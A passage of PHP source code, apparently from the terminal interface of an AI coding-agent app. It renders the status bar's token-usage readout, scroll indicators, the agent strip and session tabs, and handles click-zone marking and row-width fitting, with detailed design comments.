        }

        if ($seconds < 3600) {
            return intdiv($seconds, 60) . 'm';
        }

        if ($seconds < 86400) {
            return intdiv($seconds, 3600) . 'h';
        }

        return intdiv($seconds, 86400) . 'd';
    }

    /**
     * The status bar's context-usage readout: an absolute token count in K
     * alongside the percentage, because a bare "37%" is unactionable unless
     * the user already knows the budget by heart.
     *
     * Both numbers come from Chat ({@see Chat::contextTokens()} /
     * {@see Chat::contextTokenLimit()}) rather than being re-derived from the
     * percentage — the renderer must not hardcode a budget Chat resolves.
     *
     * The count is the whole next request — system prompt, tool schemas and
     * history — anchored on the provider's count of the last request with
     * only the rows since estimated ({@see Chat::contextOccupancy()}), the
     * same figure the context pane totals and the compaction tiers judge.
     * It keeps its leading `~` because that delta, and every figure before
     * the first response, is a script-weighted estimate
     * ({@see \SugarCraft\Code\Util\TokenEstimate}), not a tokenizer count.
     *
     * A backend with no model behind it (echo, a shelled-out command) reports
     * no window - {@see \SugarCraft\Code\Providers\EchoProvider} answers 0
     * for "unknown" precisely so it does not become the denominator - and the
     * limit shown is then
     * {@see \SugarCraft\Code\Context\ContextWindow::FALLBACK_TOKENS}, the
     * same 100,000 this bar showed before any real window was reachable. That
     * is the figure the default offline run displays, and the reason it is
     * unchanged there.
     *
     * $room is the columns the rest of the bar leaves. Forms are tried
     * widest-first and the bare percentage is always emitted as a last
     * resort: the bar may not wrap (see {@see renderStatusBar()}), but
     * dropping the readout outright would leave a narrow terminal with no
     * context signal at all.
     */
    private static function contextIndicator(Chat $chat, int $room): string
    {
        $percent = (int) round($chat->contextUsagePercent() * 100);
        $used = self::formatTokenCount($chat->contextTokens());
        $limit = self::formatTokenCount($chat->contextTokenLimit());

        // Roadmap 3.B-4 (DCP §13.2 H, `ctx 38% (−52K pruned)`): what the
        // session's ledger takes out of what the model is sent — prunes and
        // compressed sections — counted only over rows still sent, and
        // already subtracted from the figure beside it.
        $freed = $chat->contextPrunedTokens();
        $pruned = $freed > 0 ? '−' . self::formatTokenCount($freed) : '';

        $figures = ['used' => $used, 'limit' => $limit, 'percent' => $percent, 'pruned' => $pruned];
        $forms = $pruned === '' ? [
            Lang::t('tui.status.context_full', $figures),
            "~{$used}/{$limit} ({$percent}%)",
            Lang::t('tui.status.context_percent', $figures),
        ] : [
            Lang::t('tui.status.context_full_pruned', $figures),
            Lang::t('tui.status.context_compact_pruned', $figures),
            "~{$used}/{$limit} ({$percent}%)",
            "{$percent}% ({$pruned})",
            Lang::t('tui.status.context_percent', $figures),
        ];
        foreach ($forms as $form) {
            if (Width::of($form) <= $room) {
                return $form;
            }
        }

        return "{$percent}%";
    }

    /**
     * A token count as the compact "12.4K" the one-line status bar has room
     * for. A round value loses its ".0" so a whole budget reads "100K"
     * rather than the noisier "100.0K".
     */
    private static function formatTokenCount(int $tokens): string
    {
        // Always K below a million — the bar's `~0K / 100K` reads as one
        // unit — and the shared spelling above it, so a 1M window is "1M",
        // not "1000K".
        if ($tokens >= 999_950) {
            return TokenCount::compact($tokens);
        }

        $thousands = number_format($tokens / 1000, 1, '.', '');

        return rtrim(rtrim($thousands, '0'), '.') . 'K';
    }

    /**
     * "How far back am I?" readout, shown only while the transcript is
     * scrolled off the bottom (§8 E4's scrollbar-during-scroll).
     *
     * A fixed-height frame has no spare column for crush's real scrollbar
     * gutter, and the frame is clipped to the terminal anyway, so the
     * position is reported as text on the status bar the frame already
     * reserves. It hides on the state that matters — being back at the
     * newest line — rather than on a timer: the offset persists until the
     * user scrolls back down, so a timed hide would blank the only clue
     * that the newest output is off-screen while it still is.
     *
     * Reads {@see maxScrollOffset()} rather than recomputing: this runs
     * inside {@see render()}, AFTER the window slice recorded this frame's
     * own overflow.
     *
     * Returns the candidate forms widest-first so {@see renderStatusBar()} can
     * take the most informative one the row still has room for; an empty list
     * means "not scrolled, draw nothing".
     *
     * @return list<string>
     */
    private static function scrollIndicators(Chat $chat, RenderFrame $frame): array
    {
        $max = $frame->maxScrollOffset();
        $offset = max(0, min($chat->scrollOffset(), $max));
        if ($offset === 0) {
            return [];
        }

        // The compact fallback keeps the number that actually matters — how
        // far back the window is — when the full "of how many" readout would
        // not fit. Losing the readout entirely on a narrow terminal would
        // leave no clue at all that the newest output is off-screen.
        return ['↑ ' . Lang::t('tui.status.scrolled', ['offset' => $offset, 'max' => $max]) . ' · ', "↑{$offset} "];
    }

    /**
     * Render the agent status line + agent list pane, or '' when Chat has
     * no AgentManager or the manager has no active agents. See the "R20
     * wiring decision" note on this class's docblock for why AgentOutputPane
     * / the split-pane renderer are not called here; the elapsed/token/cost
     * columns are real as of W3.S5b — see {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane::managerEntries()}.
     *
     * This is the in-transcript strip. The full-pane dashboard the same data
     * feeds is {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane},
     * reached through the shell's `Pane::Agents`.
     */
    private static function renderAgentView(Chat $chat): string
    {
        $manager = $chat->agentManager();
        if ($manager === null) {
            return '';
        }

        // The dashboard's own rows — one per run, so a batch of Task calls
        // of one roster agent is listed whole here too, not as one line.
        $states = AgentDashboardPane::managerEntries($manager, $chat->agentLive());
        if ($states === []) {
            return '';
        }

        $cols = $chat->cols();
        // `render()` is handed a CONTENT width and draws its border and
        // padding outside it, so the 4 that comes off here is that chrome and
        // nothing else -- named now, because the dashboard's copy of this
        // arithmetic subtracted 2 and was wrong by exactly the padding.
        // The 40 floor is unchanged and still costs what it always did: under
        // 44 columns the floor wins and the strip wants more cells than the
        // terminal has. What E54 closes is that this used to be left to the
        // HOSTED clipWidth() alone, and the standalone path has no hosted
        // clip - the 44-cell rows escaped the fitter straight toward the
        // terminal. The block is now cut to $cols here by the same guard the
        // overlays use (below the E47 comment in renderView()), so both paths
        // reach the terminal holding the one-row-one-line invariant, and the
        // cut-vs-wrap trade is made once in clipRowsToCols(), not per caller.
        $width = AgentViewPane::contentWidth($cols, 40);

        // The status bar's first row is this pane's header, so it carries the
        // `pane:agents` click zone (§8 E3) — clicking it runs
        // the same /agents dispatch Ctrl+A does. See {@see markPaneHeader()}
        // for why the whole block is not marked, and clipRowsToCols() for why
        // the clip runs BEFORE the mark (a cut must never split a sentinel).
        $theme = $chat->theme();

        return self::markPaneHeader(
            Pane::Agents,
            self::clipRowsToCols(
                AgentStatusBar::render($states, $theme)
                . "\n" . AgentViewPane::render($states, -1, $width, self::AGENT_VIEW_MAX_ROWS, $theme),
                $cols,
            ),
        );
    }

    /**
     * Render a one-line session tab strip from {@see Chat::openTabs()} — the
     * tabs the user actually OPENED (ISS-102's open-tab model; the strip used
     * to list store rows) — with the current session bracketed. Returns ''
     * when there is no session store or fewer than 2 tabs are open — a single
     * tab isn't worth a strip, and Ctrl+Tab cycles exactly these tabs
     * (App's deck route, {@see \SugarCraft\Code\App\Tabs\SessionDeck}).
     *
     * The strip is prepended above the shell, outside every clip, so it has
     * to hold its own two invariants (audit 15b-18):
     *
     * - ONE row no wider than `$chat->cols()`. sugar-core repaints with an
     *   absolute `cursorTo()`, so a row the terminal soft-wraps paints every
     *   row below it one line low, and {@see transcriptTextRegion()} counts
     *   the strip's lines to find the shell. Each name is capped at
     *   {@see SESSION_TAB_NAME_COLS}; the layout — which tabs land on the
     *   painted row and where the `‹`/`›` scroll marks sit — is delegated to
     *   {@see SessionTabStrip} (sugar-widgets Tabs, FirstKeepingActive window:
     *   the current tab is always on the row, the same law the old anchor-fill
     *   enforced; the ` … +N` counted marker became the sibling strips' marks).
     * - No terminal markup from a name. Names are free text from `/rename`
     *   and from every other writer of the shared session.db, so each goes
     *   through {@see sessionTabName()} before it is measured.
     *
     * Zones are marked per visible tab only, after the widget paints, so no
     * zone is ever cut and a hidden tab registers nothing to click: the
     * spans carry the deck ids by index, and Mark::zone sentinels splice into
     * the view's columns after the fact (the widget sanitizes its labels, so
     * a forged sentinel can never ride in as one).
     *
     * P-TABS.g: while a shell deck hosts this chat (a tab of the WINDOW
     * list), the strip stands down entirely — the shell's own window strip
     * (or docked Sessions pane) is the one row that lists tabs then, and a
     * parked tab's chat never paints at all, so the guard is about honesty
     * of the surface, not about pixels.
     */
    private static function renderSessionTabStrip(Chat $chat): string
    {
        if ($chat->isTabHosted()) {
            return '';
        }

        $store = $chat->sessionStore();
        if ($store === null) {
            return '';
        }

        // ISS-102 (owner ruling supersedes the old R20 dormancy note): the
        // strip renders Chat's open-tab model, not the store listing. Tabs
        // enter it through every route that puts a session in front of the
        // user — the picker, Ctrl+Tab, a tab click, palette New session,
        // `/branch`, a background handoff landing. Pin-first ordering and the
        // ★ marker stay with the picker, which remains the whole-store
        // catalog; a tab is a decision the user made this run, not a row.
        $modelTabs = $chat->openTabs()->tabs();
        if (count($modelTabs) < 2) {
            return '';
        }
        $editor = $chat->titleEditor();

        $cols = max(1, $chat->cols());
        $current = $chat->currentSessionId();
        /** @var list<array{id: string, name: string, current: bool}> $tabs */
        $tabs = [];
        foreach ($modelTabs as $open) {
            $id = $open->id;
            $isCurrent = $id !== '' && $id === $current;
            // The current tab shows the LIVE name — /rename and the title
            // generator move Chat::currentSessionName() without rewriting the
            // tab; other tabs keep the name their session had when opened.
            $raw = $isCurrent ? ($chat->currentSessionName() ?? $open->sessionName) : $open->sessionName;
            $name = self::sessionTabName($raw);
            if ($name === '') {
                // ISS-102: the raw hex id was unreadable chrome, not a label.
                // A nameless session is called what it is; the bracket of the
                // current tab still singles it out, and the picker underneath
                // carries the ids.
                $name = (string) Lang::t('tui.session.untitled');
            }
            if ($isCurrent) {
                // P-A4: while the inline title editor is open the current tab
                // shows the draft as it is typed, so the user sees which tab
                // they are naming; the editor row above the input is where
                // the cursor lives.
                if ($editor !== null) {
                    $name = '✎ ' . self::sessionTabName($editor->value);
                }
            }
            $tabs[] = [
                'id' => $id,
                'name' => self::clipWithEllipsis($name, self::SESSION_TAB_NAME_COLS),
                'current' => $isCurrent,
            ];
        }

        $labels = [];
        $ids = [];
        $active = 0;
        foreach ($tabs as $i => $tab) {
            $labels[] = $tab['name'];
            $ids[] = $tab['id'];
            if ($tab['current']) {
                $active = $i;
            }
        }

        [$line, $spans] = SessionTabStrip::render($labels, $active, $cols, $chat->theme());

        // Splice the zones after the bar is painted: walk the widget's span
        // columns, keep every gap unmarked, and wrap each painted tab's cells
        // through markSessionTab — which still refuses empty, charset-invalid
        // and oversized ids and stands down entirely when mouse clicks are
        // off, so the frame carries zero sentinel pairs in exactly those
        // cases (the scanRoot fast path stays taken).
        $strip = '';
        $cursor = 0;
        foreach ($spans as [$from, $to, $index]) {
            $strip .= Width::takeAnsi(Width::dropAnsi($line, $cursor), $from - $cursor);
            $strip .= self::markSessionTab(
                $ids[$index],
                Width::takeAnsi(Width::dropAnsi($line, $from), $to - $from),
            );
            $cursor = $to;
        }
        $strip .= Width::dropAnsi($line, $cursor);

        // Backstop for terminals too narrow for even the current tab and the
        // marker (under ~8 columns). Cut with the zones removed, as
        // fitStatusBar() does, so a cut can never leave half a sentinel pair,
        // and with the shared ellipsising clip so the cut is legible as one.
        $plain = self::stripZoneMarkers($strip);

        return Width::string($plain) > $cols ? self::clipWithEllipsis($plain, $cols) : $strip;
    }

    /**
     * A session name (or id) as inert single-row text: escape sequences and
     * control bytes removed, CR/LF/TAB runs folded to one space, and every
     * Private-Use code point dropped so a name cannot forge a click zone
     * (U+E000/U+E001) or an image marker (U+E002 up) in the frame. The same
     * boundary the sidebars use ({@see PaneLabel::safe()}), on top of the
     * renderer's CR-to-LF display mapping.
     */
    private static function sessionTabName(string $raw): string
    {
        return PaneLabel::safe(Sanitize::untrustedForDisplay($raw));
    }

    /**
     * $name cut to $budget cells, ending in an ellipsis when it was cut.
     * Grapheme-aware ({@see Width::truncate()}), so a wide or combining
     * cluster is never split. A budget under one cell yields the empty string.
     *
     * The file's one shared ellipsising clip — session tabs (their narrow
     * backstop included), the key-help rows (ISS-099), and, since the CL-2 pane
     * auto-dock made the agent-composer ghost overrun a docked pane's text
     * column, {@see renderInput()}'s ghost too. The ellipsis-policy adoption
     * (W2-D) moved the transcript's compressed-section row, the live image
     * preview caption, the permission mode-hint row, and the landed-image
     * text alternative ({@see imageAltLine()}) onto it, so any row that was cut
     * says so; rows whose docblock states a reason to stay a bare chop
     * (the zone-sentinel status bar, the compaction boundary, the collapsed
     * image notice, the attachment chip) keep their markerless clip.
     */
    private static function clipWithEllipsis(string $name, int $budget): string
    {
        if (Width::string($name) <= $budget) {
            return $name;
        }
        if ($budget <= 1) {
            return $budget === 1 ? '…' : '';
        }

        return rtrim(Width::truncate($name, $budget - 1)) . '…';
    }

    /**
     * Wrap one session tab label in a `tab:<id>` click zone (
     * §8 E2), so the cells it lands on can be turned back into the session
     * they belong to by {@see Chat::update()}.
     *
     * Only the label is marked, never the `|` separators: a click on the gap
     * between two tabs is ambiguous, and leaving it unmarked makes it a no-op
     * rather than a coin flip.
     *
     * Marking is skipped entirely when clicks are off. That is not just an
     * optimisation of a dead feature: with no marker anywhere in the frame,
     * {@see scanRoot()} keeps its `str_contains()` fast path and skips the
     * ~24ms grapheme walk, so disabling the mouse also buys back the render
     * cost of supporting it.
     */
    private static function markSessionTab(string $id, string $label): string
    {
        $zoneId = self::SESSION_TAB_ZONE_PREFIX . $id;

        if (
            $id === ''
            || !Chat::mouseClicksEnabled()
            || preg_match(self::ZONE_ID_CHARSET, $id) !== 1
            || strlen($zoneId) > Mark::MAX_ID_BYTES
        ) {
            return $label;
        }

        return Mark::zone($zoneId, $label);
    }

    /**
     * Wrap one on-screen region in a `pane:<name>` click zone (
     * §8 E3), so a click on it can be turned back into the {@see Pane} it
     * belongs to by {@see Chat::update()}.
     *
     * No id validation here, unlike {@see markSessionTab()}: a pane id is a
     * `Pane` case's own `value` (a lowercase ASCII literal in the enum), not
     * a string that arrived from disk, so it cannot fall outside
     * {@see Mark}'s charset and make `Mark::wrap()` throw inside `view()`.
     *
     * Marking is skipped when clicks are off, for the reason spelled out on
     * {@see markSessionTab()}: with no marker anywhere in the frame
     * {@see scanRoot()} keeps its `str_contains()` fast path.
     *
     * @param string $content MUST be a single line — see {@see markPaneHeader()}.
     */
    private static function markPane(Pane $pane, string $content): string
    {
        if ($content === '' || !Chat::mouseClicksEnabled()) {
            return $content;
        }

        return Mark::zone(self::PANE_ZONE_PREFIX . $pane->value, $content);
    }

    /**
     * Remember that $label's row should become a `toolcall:<key>` click zone
     * (§8 E5). Called as the transcript is built; the actual
     * {@see Mark::zone()} happens later in {@see markToolCalls()}, for the
     * layout reason documented on {@see $toolCallZones}.
     *
     * $key is validated the way {@see markSessionTab()} validates a session
     * id, and for the same reason: it is `ToolResult::$id`, which is whatever
     * the provider (ultimately the model) put in the tool call, so an id
     * carrying anything outside {@see Mark}'s charset would throw from inside
     * `view()` and take the TUI down. An unmarkable row simply stays
     * unclickable — Ctrl+O still expands it.
     *
     * A key already recorded this frame is skipped rather than recorded
     * twice: duplicate ids make {@see \SugarCraft\Mouse\Scan::parse()} throw,
     * and {@see scanRoot()} answers a throw by clearing the registry, which
     * would cost the whole frame its zones. Keys collide when a result has no
     * id and shares its name with an earlier one — those two rows already
     * share a single expanded-state entry, so only one of them could have
     * shown an independent result anyway.
     */
    private static function recordToolCallZone(string $key, string $label, RenderFrame $frame): void
    {
        $zoneId = self::TOOL_CALL_ZONE_PREFIX . $key;

        if (
            $key === ''
            || !Chat::mouseClicksEnabled()
            || preg_match(self::ZONE_ID_CHARSET, $key) !== 1
            || strlen($zoneId) > Mark::MAX_ID_BYTES
        ) {
            return;
        }

        $frame->recordToolCallZone($key, $label);
    }

    /**
     * Turn each row recorded by {@see recordToolCallZone()} into a click zone
     * on the already-bordered, already-padded shell (§8 E5).
     *
     * Rows are located by their label text rather than by index because the
     * shell adds its own border/padding rows and a tool block is preceded by
     * a variable number of transcript lines. Each shell row is claimed at
     * most once and searching resumes from the row after the last claim, so
     * two results that render an identical label (same tool, same status, no
     * ids) map to the two rows in the order they were emitted instead of both
     * resolving to the first one.
     *
     * The WHOLE row is wrapped, borders included: the label already spans
     * most of it, and a click landing on the padding beside a tool row has no
     * other meaning, so a generous target beats an exact one here. It stays a
     * single-line zone, which is what keeps it clip-safe — see
     * {@see markPaneHeader()} for what a multi-row zone does when
     * {@see render()} slices the frame to the terminal's height.
     */
    private static function markToolCalls(string $shell, RenderFrame $frame): string
    {
        $zones = $frame->toolCallZones();
        if ($zones === []) {
            return $shell;
        }

        $lines = explode("\n", $shell);
        $from  = 0;
        foreach ($zones as $zone) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                if (str_contains($lines[$i], $zone['label'])) {
                    $lines[$i] = Mark::zone(self::TOOL_CALL_ZONE_PREFIX . $zone['id'], $lines[$i]);
                    $from      = $i + 1;

                    break;
                }
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Find the rows of the fitted body that {@see markToolCalls()} and
     * {@see markAgentLines()} would mark over the WHOLE body, with $layout's
     * incremental searches ({@see ZoneLabelSearch}), which do not read the
     * rows above the first one that changed; {@see applyZoneClaims()} then
     * marks the ones inside the painted rows, so a windowed frame's zones
     * are the whole render's.
     *
     * @param list<string> $pieces     the fitted body, see {@see fitPieces()}
     * @param list<int>    $pieceLines
     */
    private static function searchTranscriptZones(TranscriptLayout $layout, RenderFrame $frame, array $pieces, array $pieceLines, int $rows, int $sameToolZones, int $sameAgentZones, int $sameRows): void
    {
        $read = self::bodyRowReader($pieces, $pieceLines, $rows);
        $zones = $frame->toolCallZones();
        $tools = $layout->toolSearch;
        $tools->run(
            array_column($zones, 'label'),
            null,
            static fn(int $row, string $label): bool => str_contains($read($row), $label),
            $rows,
            $sameToolZones,
            $sameRows,
        );

        // The agent-line pass reads the rows as markToolCalls() left them.
        $lines = $frame->agentLineZones();
        $ids = array_column($zones, 'id');
        $plain = [];
        $layout->agentSearch->run(
            array_column($lines, 'label'),
            array_column($lines, 'id'),
            static function (int $row, string $label) use ($read, $tools, $ids, &$plain): bool {
                if (!isset($plain[$row])) {
                    $zone = $tools->claimant($row);
                    $plain[$row] = \SugarCraft\Core\Util\Ansi::strip(
                        $zone === null ? $read($row) : Mark::zone(self::TOOL_CALL_ZONE_PREFIX . $ids[$zone], $read($row)),
                    );
                }

                return str_contains($plain[$row], $label);
            },
            $rows,
            $sameAgentZones,
            min($sameRows, $tools->firstChangedClaim()),
        );
        self::$windowStats['scannedRows'] = $tools->scanned() + $layout->agentSearch->scanned();
    }

    /**
     * Row $i of the body the pieces join to, split out of its piece on
     * first use. The searches read rows mostly in order, near where the
     * last read was, so the reader keeps its place rather than a prefix
     * sum over every piece.
     *
     * @param  list<string> $pieces
     * @param  list<int>    $pieceLines
     * @return \Closure(int): string
     */
    private static function bodyRowReader(array $pieces, array $pieceLines, int $rows): \Closure
    {
        $piece = \count($pieces);
        $start = $rows;
        $split = [];

        return static function (int $row) use ($pieces, $pieceLines, &$piece, &$start, &$split): string {
            while ($row < $start) {
                $piece--;
                $start -= $pieceLines[$piece];
            }
            while ($row >= $start + $pieceLines[$piece]) {
                $start += $pieceLines[$piece];
                $piece++;
            }
            $split[$piece] ??= explode("\n", $pieces[$piece]);

            return $split[$piece][$row - $start];
        };
    }

    /**
     * $shell, which holds the body from row $firstRow down, with the rows
     * {@see searchTranscriptZones()} claimed inside it wrapped in their
     * zones: the tool-call zone first, as {@see markToolCalls()} runs first,
     * then the agent-line zone.
     */
    private static function applyZoneClaims(string $shell, int $firstRow, TranscriptLayout $layout, RenderFrame $frame): string
    {
        $marks = [
            [self::TOOL_CALL_ZONE_PREFIX, array_column($frame->toolCallZones(), 'id'), $layout->toolSearch->claims($firstRow)],
            [self::AGENT_LINE_ZONE_PREFIX, array_column($frame->agentLineZones(), 'id'), $layout->agentSearch->claims($firstRow)],
        ];
        if ($marks[0][2] === [] && $marks[1][2] === []) {
            return $shell;
        }
        $lines = explode("\n", $shell);
        foreach ($marks as [$prefix, $ids, $claims]) {
            foreach ($claims as $row => $zone) {
                if (isset($lines[$row - $firstRow])) {
                    $lines[$row - $firstRow] = Mark::zone($prefix . $ids[$zone], $lines[$row - $firstRow]);
                }
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Mark only the FIRST line of a multi-line block as the pane's zone —
     * its header row, which is the "title/border region" §8 E3 asks for.
     *
     * Deliberately not the whole block. {@see render()} clips `$content` to
     * the terminal's height by dropping leading LINES, so a zone spanning
     * several rows can lose its opening sentinel while the closing one
     * survives. {@see \SugarCraft\Mouse\Scan::parse()} skips that orphan
     * close and registers NO zone for it (sugar-mouse's malformed-markup
     * matrix: lenient by design, because viewport clipping is exactly how an
     * orphan arises) — so the pane's surviving rows would silently stop
     * answering clicks. A single-line zone is clipped whole or not at all,
     * so it is either fully clickable or absent, never half-registered.
     */
    private static function markPaneHeader(Pane $pane, string $block): string
    {
        $lines = explode("\n", $block);
        $lines[0] = self::markPane($pane, $lines[0]);

        return implode("\n", $lines);
    }

    /**
     * Hold every row of the transcript to $width display cells, wrapping the
     * ones that overflow.
     *
     * This is the invariant half of the width fix, and it exists because
     * threading the width into SugarMarkdown is NOT sufficient. `withWordWrap()`
     * wraps paragraphs, blockquotes and list items and deliberately leaves
     * code blocks and tables alone ("they have their own width semantics" —
     * `SugarCraft\Markdown\Renderer::withWordWrap()`), and a fenced code block
     * carrying a 150-column line is ordinary output for a coding agent. So the
     * pane width has to be enforced over the finished bytes as well as
     * requested of the producer.
     *
     * Why this matters is the same reason {@see renderDiff()} truncates and
     * {@see renderStatusBar()} fits rather than wraps: sugar-core's `Renderer`
     * repaints rows with an ABSOLUTE `cursorTo($row, 1)`, so one logical line
     * per physical row is a hard invariant. An over-wide row is soft-wrapped
     * by the TERMINAL, every row after it slides down, and the repaint lands
     * on stale coordinates — the shape of the "text ends up in the status bar"
     * class of bug. On the hosted shell path the same over-wide row instead
     * hits `ChatPane`'s `Style::width()`, which truncates (sugar-style
     * truncates for `width()`, it does not wrap), so the reply is silently cut
     * off mid-sentence — the reported symptom.
     *
     * WRAP, not truncate. {@see Width::wrapAnsi()} is what SugarMarkdown itself
     * wraps with, it is ANSI-aware, and it preserves the content. Truncating
     * the body of a reply deletes the thing the user is trying to read;
     * {@see renderDiff()} and {@see toolCallSuffix()} truncate because a
     * horizontal cut reads naturally on a diff row and on a trailing command
     * echo, which is not true of prose or of a code line. Where the wrap
     * cannot deliver the bound, {@see hardFit()} is the backstop and the cut
     * is deliberate — a bound that is provably false is worse than a visible
     * cut, because the whole frame below an over-wide row is painted at the
     * wrong coordinates.
     *
     * Two rows are exempt, for reasons that are not cosmetic:
     *
     * - Rows that already fit keep their VISIBLE bytes untouched (only
     *   {@see balanceSgr()} may add zero-width SGR/OSC to them, and only when
     *   the row inherits or leaves an open state). BYTE-identical, and that is
     *   a real branch rather than a shortcut around
     *   `Width::truncateAnsi($row, $width)`: `Width::of()` measures
     *   `Ansi::strip($row)`, which consumes a TWO-BYTE escape ending in an
     *   ECMA-48 Fe final (0x40-0x5f — ESC-backslash, `ESC P`, `ESC M`) as zero
     *   cells, while `truncateAnsi()`'s scanner passes through `ESC [` and
     *   `ESC ]` only and so reads that second byte as one VISIBLE cell. Ten
     *   `a` + ESC-backslash pairs measure 10 cells here and come back from
     *   `truncateAnsi(…, 10)` as 5 — half the row deleted on the one path
     *   whose contract is to touch nothing. Nothing delivers such a row today
     *   (measured: assistant prose, a fence, inline code, a user message and a
     *   diff body all arrive with the escape already scrubbed), so the branch
     *   is pinned where it is decided, by
     *   PaneWidthInvariantTest::testTheFitterPassesAFittingRowThroughUntouchedWhereTruncateAnsiWouldCutIt().
     *   That same pass-through is what keeps the pixel-graphics markers safe:
     *   `ImageOverlay::markerBlock()` emits a marker cell plus padding at
     *   `max(1, min(IMAGE_COLS, $width))` cells,
     *   which is `$width` itself on any terminal of 46 columns or fewer — i.e.
     *   the marker row sits exactly ON this `<=` boundary rather than
     *   comfortably inside it. Take the wrap branch there and
     *   `Width::wrapAnsi()`'s `rtrim()` deletes the reserved cells outright
     *   (measured at cols=46: 92 bytes and 46 cells intact, 72 bytes and 26
     *   cells once the fast path is lost), so the boundary is a `<=` on
     *   purpose and is swept at 26/34/46 by
     *   PaneWidthInvariantTest::testAnImageMarkerRowSurvivesTheFitterAtTheBoundaryWidths().
     *   Identifying marker rows by their leading Private-Use codepoint would be
     *   WRONG here — U+E000 is also {@see \SugarCraft\Mouse\Sentinel::OPEN},
     *   and a model reply can contain any PUA codepoint it likes.
     * - A tool-call row is TRUNCATED rather than wrapped. Its whole row is a
     *   single-line click zone that {@see markToolCalls()} locates by
     *   `str_contains()` on the recorded label; wrapping would split the label
     *   across two rows (losing the zone) and turn a deliberately single-line
     *   zone into a multi-row one, which {@see markPaneHeader()} documents as
     *   the way an orphaned sentinel reaches `Scan::parse()` and silently
     *   costs that zone its clickability.
     *
     * No zone sentinel can be split by this: every {@see \SugarCraft\Mouse\Mark}
     * caller in this class runs LATER than the one call site
     * ({@see renderView()}), and the untrusted paths strip bare sentinels out
     * of model text before it ever reaches here.
     *
     * The style balance runs over the WHOLE body, not per over-wide row, and
     * this is a fix for a regression the width thread-through introduced: now
     * that SugarMarkdown wraps, most wrapping happens inside SugarMarkdown and
     * its rows arrive here already fitting, so they take the fast path and
     * used to reach the terminal exactly as SugarMarkdown left them —
     * unbalanced. Measured at cols=60, a bold clause spanning a SugarMarkdown
     * wrap opened `ESC[1m` on its first row and closed it nowhere: the border
     * glyph inherited the bold and the continuation row rendered plain.
     * Carrying one SgrState across every row is what fixes both that and the
     * wrap this method does itself.
     *
     * BLOCK BY BLOCK. The result is the fit of `implode("\n\n", $blocks)`, byte
     * for byte: the join puts one blank row between two blocks, and a block's
     * rows are fitted the same wherever it sits; only the style state carried
     * in from the rows above differs. So each block is fitted on its own with
     * that state carried across, and each of the first $settled blocks that
     * starts in the default state, as almost every block does, is served from
     * {@see $fittedBlockMemo}: fitted once per distinct (bytes, width) rather
     * than on every frame. See {@see FittedBlockMemo} for what the memo has to
     * re-check, and why.
     *
     * @param list<string> $blocks  the frame's blocks, oldest first
     * @param int          $settled how many leading blocks are settled
     *                              transcript, worth memoizing; the live blocks
     *                              after them change from frame to frame
     */
    private static function fitToPane(array $blocks, int $width, RenderFrame $frame, int $settled = 0): string
    {
        return implode("\n", self::fitPieces($blocks, $width, $frame, $settled)[0]);
    }

    /**
     * {@see fitToPane()} before the final join: the fitted body as pieces
     * that join with "\n" to it, block and gap row alternating (block 0,
     * gap, block 1, gap, ...), and how many rows each piece holds. A block
     * piece sits at index `2 * block`. The windowed transcript reads the line
     * counts to find which blocks reach the viewport and how many rows lie
     * above them, without joining or scanning the rows it will not show.
     *
     * @param  list<string> $blocks
     * @return array{0: list<string>, 1: list<int>}
     */
    private static function fitPieces(array $blocks, int $width, RenderFrame $frame, int $settled = 0): array
    {
        if ($width <= 0) {
            $out = [];
            $lines = [];
            foreach ($blocks as $i => $block) {
                if ($i > 0) {
                    $out[] = '';
                    $lines[] = 1;
                }
                $out[] = $block;
                $lines[] = substr_count($block, "\n") + 1;
            }

            return [$out, $lines];
        }

        $memo = self::$fittedBlockMemo ??= new FittedBlockMemo();
        $memo->beginFrame($frame->toolRowHeads());
        $initial = self::initialSgrState();
        $state = $initial;
        $parser = null;
        $out = [];
        $lines = [];
        foreach ($blocks as $i => $block) {
            if ($i > 0) {
                [$out[], $state, $parser] = self::fitGap($state, $parser, $initial);
                $lines[] = 1;
            }
            [$out[], $lines[], $state, $parser] = self::fitBlock($block, $width, $frame, $memo, $i < $settled, $state, $parser, $initial);
        }

        return [$out, $lines];
    }

    /**
     * {@see fitPieces()} for the windowed walk, written into $layout in
     * place: the pieces of the blocks above the walk's reuse point are last
     * frame's, fitted again only for a block whose bytes changed in place or,
     * when the frame's set of tool-row heads changed, a block with an
     * over-wide row. A changed block's new end state is carried down until a
     * block ends in the state it ended in before. The blocks from the reuse
     * point on, and the live blocks after the settled ones, are fitted as
     * every frame fitted them.
     *
     * @param  list<string>         $blocks
     * @param  array<string, mixed> $draft  {@see renderHistory()}'s
     * @return array{0: list<string>, 1: list<int>, 2: int} the pieces, their
     *         row counts, and the first piece whose rows may differ from last
     *         frame's
     */
    private static function fitLayout(array $blocks, int $width, RenderFrame $frame, int $settled, TranscriptLayout $layout, array $draft): array
    {
        // Half-written until commitLayout(): a throw on the way leaves the
        // next frame to walk every block.
        $layout->valid = false;
        $memo = self::$fittedBlockMemo ??= new FittedBlockMemo();
        $heads = $frame->toolRowHeads();
        $memo->beginFrame($heads);
        $initial = self::initialSgrState();
        $reuse = $draft['reuse'];
        $refit = $draft['patched'];
        if ($reuse > 0 && !self::sameHeadSet($heads, $layout->heads)) {
            foreach ($layout->headSensitive as $i => $_) {
                if ($i < $reuse) {
                    $refit[$i] = true;
                }
            }
        }
        ksort($refit);
        $changed = PHP_INT_MAX;
        $i = -1;
        foreach (array_keys($refit) as $from) {
            if ($from <= $i) {
                continue;
            }
            [$state, $parser] = self::layoutExit($layout, $from - 1, $initial);
            for ($i = $from; $i < $reuse; $i++) {
                if ($i > 0) {
                    [$gap, $state, $parser] = self::fitGap($state, $parser, $initial);
                    if ($gap !== $layout->pieces[2 * $i - 1]) {
                        $layout->pieces[2 * $i - 1] = $gap;
                        $changed = min($changed, 2 * $i - 1);
                    }
                }
                [$text, $rows, $state, $parser, $sensitive] = self::fitBlock($blocks[$i], $width, $frame, $memo, true, $state, $parser, $initial);
                self::$windowStats['refitted']++;
                if ($text !== $layout->pieces[2 * $i]) {
                    $layout->pieces[2 * $i] = $text;
                    $layout->pieceLines[2 * $i] = $rows;
                    $changed = min($changed, 2 * $i);
                }
                $settles = $parser === null && !isset($layout->exitParsers[$i]) && $state == $layout->exits[$i];
                self::noteLayoutExit($layout, $i, $state, $parser, $sensitive);
                if ($settles) {
